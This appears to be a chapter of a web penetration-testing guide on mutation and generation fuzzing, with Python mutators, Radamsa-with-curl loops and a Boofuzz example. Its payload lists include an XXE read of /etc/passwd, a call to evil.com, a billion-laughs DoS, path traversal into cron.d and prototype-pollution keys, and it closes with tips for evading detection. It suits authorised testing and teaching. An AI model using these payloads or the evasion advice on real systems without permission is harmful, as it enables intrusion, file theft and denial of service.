# Mutation and Generation Fuzzing

> **OWASP Mapping:** N/A — Methodology
> **OWASP Top 10:** N/A
> **CWE:** N/A
> **Detection Risk:** Medium
> **Impact Risk:** Low

---

## Strategic Overview

Wordlist-based fuzzing tests known values against known inputs. But what happens when the input format is unknown, the vulnerability class is novel, or the application parses complex structured data? Mutation-based and generation-based fuzzing address these scenarios by creating test inputs programmatically rather than selecting them from pre-built lists.

Mutation-based fuzzing transforms valid inputs through random or semi-random modifications -- bit flips, byte insertions, field truncation -- producing variants that are close enough to valid inputs to pass initial parsing but different enough to trigger edge-case handling bugs. Generation-based fuzzing constructs inputs from a formal grammar or protocol specification, producing structurally valid inputs with targeted invalid field values.

Both approaches complement wordlist fuzzing and are particularly effective against parsers, file upload handlers, binary protocols, and applications that process complex structured data.

## Technical Deep-Dive

### Mutation-Based Fuzzing

Mutation strategies apply transformations to valid seed inputs:

**Bit Flipping**
Flip individual bits in the input. Effective against binary formats and checksums.

```python
import random

def bit_flip(data, num_flips=1):
    """Flip random bits in a byte string."""
    data = bytearray(data)
    for _ in range(num_flips):
        byte_idx = random.randint(0, len(data) - 1)
        bit_idx = random.randint(0, 7)
        data[byte_idx] ^= (1 << bit_idx)
    return bytes(data)

# Example
original = b"username=admin&password=secret"
mutated = bit_flip(original, 3)
```

**Byte Insertion, Deletion, Substitution**

```python
import random

def byte_insert(data):
    """Insert a random byte at a random position."""
    data = bytearray(data)
    pos = random.randint(0, len(data))
    data.insert(pos, random.randint(0, 255))
    return bytes(data)

def byte_delete(data):
    """Delete a random byte."""
    data = bytearray(data)
    if len(data) > 0:
        pos = random.randint(0, len(data) - 1)
        del data[pos]
    return bytes(data)

def byte_substitute(data):
    """Replace a random byte with a random value."""
    data = bytearray(data)
    if len(data) > 0:
        pos = random.randint(0, len(data) - 1)
        data[pos] = random.randint(0, 255)
    return bytes(data)
```

**Boundary Value Injection**
Replace numeric values with boundary values (0, -1, MAX_INT, empty):

```python
BOUNDARY_VALUES = [
    b"0", b"-1", b"1", b"-0",
    b"2147483647", b"2147483648",      # INT32 max, max+1
    b"-2147483648", b"-2147483649",    # INT32 min, min-1
    b"9999999999999999",               # Large number
    b"", b" ", b"\x00",               # Empty / null
    b"NaN", b"Infinity", b"-Infinity", # Special floats
    b"true", b"false", b"null",        # Type confusion
]

def boundary_inject(data, delimiter=b"="):
    """Replace values after delimiter with boundary values."""
    results = []
    if delimiter in data:
        key, value = data.split(delimiter, 1)
        for boundary in BOUNDARY_VALUES:
            results.append(key + delimiter + boundary)
    return results
```

**Format String Insertion**

```python
FORMAT_STRINGS = [
    b"%s", b"%d", b"%x", b"%n", b"%p",
    b"%s%s%s%s%s%s%s%s%s%s",
    b"%.1024d", b"%99999999s",
    b"AAAA%08x.%08x.%08x.%08x",
]
```

**Special Character Injection**

```python
SPECIAL_CHARS = [
    b"'", b'"', b"\\", b"\x00",
    b"<", b">", b"&", b"|", b";",
    b"`", b"$()", b"{{", b"}}",
    b"../", b"..\\", b"%00",
    b"\r\n", b"\n", b"\r",
    b"\xff", b"\xfe",
]
```

### Radamsa Usage

Radamsa is a general-purpose fuzzer that applies sophisticated mutations to seed inputs. It excels at finding bugs that simple mutations miss because it applies context-aware transformations.

**Installation:**

```bash
# From source
git clone https://gitlab.com/akihe/radamsa.git
cd radamsa && make && sudo make install

# Or via package manager (some distros)
apt install radamsa
```

**Basic Usage:**

```bash
# Mutate a string
echo "valid_input" | radamsa
# Output varies: "val\x00id_input", "valid_inputvalid_input", "valid_inpu", etc.

# Generate multiple mutations
echo "test123" | radamsa -n 10

# Mutate from a seed file
radamsa seed_input.txt

# Generate multiple output files
radamsa -n 1000 -o fuzz_%n.txt seed_input.txt
```

**Radamsa with HTTP fuzzing via curl:**

```bash
# Fuzz a GET parameter
for i in $(seq 1 100); do
  payload=$(echo "normal_value" | radamsa)
  response=$(curl -s -o /dev/null -w "%{http_code}:%{size_download}:%{time_total}" \
    "https://target.com/search?q=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$payload'''))")")
  echo "$i: $response"
done

# Fuzz a POST body
for i in $(seq 1 200); do
  body=$(echo '{"username":"admin","password":"test123"}' | radamsa)
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    -d "$body" "https://target.com/api/login")
  if [ "$status" != "400" ] && [ "$status" != "422" ]; then
    echo "Interesting: $status with body: $body"
  fi
done

# Fuzz file upload content
echo "GIF89a" > seed_image.gif
radamsa -n 50 -o fuzz_image_%n.gif seed_image.gif
for f in fuzz_image_*.gif; do
  curl -s -o /dev/null -w "%{http_code} " \
    -F "file=@$f;type=image/gif" "https://target.com/upload"
done
```

### Generation-Based Fuzzing

Generation-based fuzzing constructs inputs from a formal specification rather than mutating existing inputs. This produces structurally valid inputs that exercise deep application logic.

**When to use generation-based fuzzing:**
- API with documented schema (OpenAPI, protobuf, GraphQL)
- Well-defined protocols (WebSocket binary, custom TCP)
- Structured data formats (JSON, XML, multipart)
- When mutation fuzzing produces too many parser-rejected inputs

### Protocol-Aware Fuzzing with Boofuzz

Boofuzz is a fork of Sulley, designed for protocol fuzzing. While primarily used for network protocols, it applies to any structured binary format including WebSocket binary frames.

**Installation:**

```bash
pip install boofuzz
```

**Basic Boofuzz Example:**

```python
from boofuzz import *

def main():
    session = Session(
        target=Target(
            connection=TCPSocketConnection("target.com", 8080)
        ),
    )

    # Define the protocol structure
    s_initialize("HTTP_REQUEST")
    s_string("GET", fuzzable=False)
    s_delim(" ", fuzzable=False)
    s_string("/api/endpoint", name="path")
    s_delim(" ", fuzzable=False)
    s_string("HTTP/1.1", fuzzable=False)
    s_static("\r\n")
    s_string("Host", fuzzable=False)
    s_delim(": ", fuzzable=False)
    s_string("target.com", name="host")
    s_static("\r\n")
    s_string("Content-Length", fuzzable=False)
    s_delim(": ", fuzzable=False)
    s_size("body", output_format="ascii")
    s_static("\r\n\r\n")
    s_string('{"key":"value"}', name="body")

    session.connect(s_get("HTTP_REQUEST"))
    session.fuzz()

if __name__ == "__main__":
    main()
```

### Format-Specific Mutation Strategies

**JSON Mutations:**

```python
import json
import random
import copy

def mutate_json(data):
    """Apply random mutations to a JSON object."""
    mutations = []
    obj = json.loads(data) if isinstance(data, str) else copy.deepcopy(data)

    # Key injection: add unexpected keys
    injected = copy.deepcopy(obj)
    injected["__proto__"] = {"admin": True}
    mutations.append(json.dumps(injected))

    injected2 = copy.deepcopy(obj)
    injected2["constructor"] = {"prototype": {"isAdmin": True}}
    mutations.append(json.dumps(injected2))

    # Type changing: convert string values to other types
    for key in obj:
        if isinstance(obj[key], str):
            for new_val in [0, True, None, [], {}, [obj[key]]]:
                m = copy.deepcopy(obj)
                m[key] = new_val
                mutations.append(json.dumps(m))

    # Deep nesting
    nested = copy.deepcopy(obj)
    deep = {"a": {"a": {"a": {"a": {"a": "deep"}}}}}
    for _ in range(20):
        deep = {"a": deep}
    nested["deep"] = deep
    mutations.append(json.dumps(nested))

    # Large arrays
    arrayed = copy.deepcopy(obj)
    arrayed["large"] = ["A"] * 10000
    mutations.append(json.dumps(arrayed))

    # Unicode keys
    uni = copy.deepcopy(obj)
    uni["\u0000admin"] = True
    uni["admi\u006e"] = True  # normalized 'n'
    mutations.append(json.dumps(uni))

    return mutations

# Usage
original = '{"username": "admin", "role": "user"}'
for mutated in mutate_json(original):
    print(mutated[:100])
```

**XML Mutations:**

```python
XML_MUTATIONS = [
    # Entity injection
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<root><user>&xxe;</user></root>',

    # Namespace abuse
    '<root xmlns:evil="http://evil.com"><evil:admin>true</evil:admin></root>',

    # CDATA sections
    '<root><user><![CDATA[<script>alert(1)</script>]]></user></root>',

    # Processing instructions
    '<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="http://evil.com/xsl"?>'
    '<root><user>test</user></root>',

    # Billion laughs (DoS - use with caution)
    '<?xml version="1.0"?><!DOCTYPE lolz ['
    '<!ENTITY lol "lol">'
    '<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">'
    '<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">'
    ']><root>&lol3;</root>',

    # Oversized attributes
    '<root attr="' + 'A' * 100000 + '"><user>test</user></root>',
]
```

**Multipart Mutations:**

```python
MULTIPART_MUTATIONS = [
    # Boundary manipulation
    ("boundary=----mutated\x00boundary", "Normal content"),

    # Duplicate Content-Disposition
    ("boundary=----normal",
     '------normal\r\nContent-Disposition: form-data; name="file"; '
     'filename="test.txt"\r\nContent-Disposition: form-data; name="file"; '
     'filename="evil.php"\r\nContent-Type: text/plain\r\n\r\nfile content'),

    # Filename with path traversal
    ("boundary=----normal",
     '------normal\r\nContent-Disposition: form-data; name="file"; '
     'filename="../../../etc/cron.d/evil"\r\nContent-Type: text/plain\r\n\r\ncontent'),

    # Field injection via multipart
    ("boundary=----normal",
     '------normal\r\nContent-Disposition: form-data; name="file"; '
     'filename="test.txt"\r\nContent-Type: text/plain\r\n\r\ncontent\r\n'
     '------normal\r\nContent-Disposition: form-data; name="role"\r\n\r\nadmin'),
]
```

### Building a Custom Python Mutator

A composable HTTP parameter mutator that applies random mutations:

```python
import random
import string
import urllib.parse
import requests

class HttpParamMutator:
    """Applies random mutations to HTTP parameters."""

    SPECIAL = ["'", '"', '<', '>', '&', '|', ';', '`', '$()', '{{}}',
               '../', '..\\', '%00', '\r\n', '\n', '\x00', '%s%s%s']
    BOUNDARIES = ['', '0', '-1', '2147483647', '-2147483648',
                  'null', 'true', 'false', 'NaN', 'undefined']

    def __init__(self, seed_params):
        """seed_params: dict of parameter names to valid values."""
        self.seed = seed_params

    def mutate(self):
        """Return a mutated copy of seed parameters."""
        params = dict(self.seed)
        key = random.choice(list(params.keys()))
        strategy = random.choice([
            self._inject_special, self._boundary_value,
            self._type_confuse, self._overflow,
            self._duplicate_key, self._encoding_variation
        ])
        return strategy(params, key)

    def _inject_special(self, params, key):
        params[key] = params[key] + random.choice(self.SPECIAL)
        return params

    def _boundary_value(self, params, key):
        params[key] = random.choice(self.BOUNDARIES)
        return params

    def _type_confuse(self, params, key):
        original = params[key]
        params[key] = random.choice([
            f'["{original}"]', f'{{"key":"{original}"}}',
            'true', 'null', '0', f'[{original}]'
        ])
        return params

    def _overflow(self, params, key):
        params[key] = 'A' * random.choice([256, 1024, 4096, 65536])
        return params

    def _duplicate_key(self, params, key):
        # Return raw query string with duplicate key
        params[key + '\x00'] = 'injected'
        return params

    def _encoding_variation(self, params, key):
        val = params[key]
        enc = random.choice(['double_url', 'unicode', 'hex'])
        if enc == 'double_url':
            params[key] = urllib.parse.quote(urllib.parse.quote(val))
        elif enc == 'unicode':
            params[key] = ''.join(f'\\u{ord(c):04x}' for c in val)
        elif enc == 'hex':
            params[key] = ''.join(f'%{ord(c):02x}' for c in val)
        return params

    def fuzz(self, url, method='GET', iterations=100):
        """Run fuzzing campaign and return anomalies."""
        # Get baseline response
        baseline = requests.request(method, url, params=self.seed)
        baseline_len = len(baseline.content)
        baseline_status = baseline.status_code
        anomalies = []

        for i in range(iterations):
            mutated = self.mutate()
            try:
                if method == 'GET':
                    resp = requests.get(url, params=mutated, timeout=10)
                else:
                    resp = requests.post(url, data=mutated, timeout=10)

                if (resp.status_code != baseline_status or
                    abs(len(resp.content) - baseline_len) > 100):
                    anomalies.append({
                        'iteration': i,
                        'params': mutated,
                        'status': resp.status_code,
                        'length': len(resp.content),
                    })
            except Exception as e:
                anomalies.append({
                    'iteration': i,
                    'params': mutated,
                    'error': str(e),
                })

        return anomalies

# Usage
mutator = HttpParamMutator({'username': 'admin', 'action': 'view'})
results = mutator.fuzz('https://target.com/api/users', iterations=200)
for r in results:
    print(r)
```

### When Mutation Beats Wordlists

| Scenario | Winner | Why |
|----------|--------|-----|
| Unknown input format | Mutation | No wordlist exists for the format |
| Binary data (file upload, WebSocket) | Mutation | Wordlists are text-oriented |
| Custom protocol testing | Mutation/Generation | Protocol-specific mutations needed |
| Parser bug hunting | Mutation | Edge cases in parsing logic |
| Known vulnerability class (SQLi) | Wordlists | Proven payloads are more efficient |
| Directory/endpoint discovery | Wordlists | Paths follow naming conventions |
| Parameter name discovery | Wordlists | Parameter names follow patterns |
| Credential testing | Wordlists | Known credentials/patterns |

### When Wordlists Beat Mutation

Wordlists excel when you know what you are looking for. SQL injection payloads, XSS vectors, directory names, and common parameter names are well-cataloged. Using a curated wordlist for these is orders of magnitude more efficient than hoping random mutations produce a valid SQL injection payload.

The ideal approach combines both: use wordlists for known vulnerability classes and mutation fuzzing for unknown input handling, parser bugs, and edge cases.

## Detection & Mitigation Awareness

**Detection Indicators:**
- High volume of malformed or syntactically invalid requests
- Requests containing binary/control characters in text fields
- Unusual Content-Length values (very large or mismatched)
- Server errors (500) correlated with malformed input patterns
- WAF alerts for known mutation patterns (null bytes, format strings)

**Evasion Considerations:**
- Mutation fuzzing naturally produces varied payloads that are hard to signature
- Spread mutations across time to avoid volume-based detection
- Mix mutated requests with legitimate traffic patterns
- Use mutations that produce valid-looking but semantically incorrect inputs

## Cross-References

- [Fuzzing Fundamentals](fuzzing-fundamentals.md) -- overall fuzzing methodology and when to use each approach
- [Payload Mutation for WAF Evasion](../13-waf-and-filter-evasion/payload-mutation.md) -- using mutation to bypass web application firewalls
- [Parameter and Input Fuzzing](parameter-and-input-fuzzing.md) -- wordlist-based parameter fuzzing techniques
- [API Fuzzing](api-fuzzing.md) -- schema-based generation fuzzing for APIs

## References

- Radamsa (https://gitlab.com/akihe/radamsa)
- Boofuzz (https://github.com/jtpereyda/boofuzz)
- The Fuzzing Book (https://www.fuzzingbook.org/)
- OWASP Fuzzing Guide (https://owasp.org/www-community/Fuzzing)
- AFL (American Fuzzy Lop) (https://lcamtuf.coredump.cx/afl/)
- Schemathesis (https://schemathesis.readthedocs.io/)
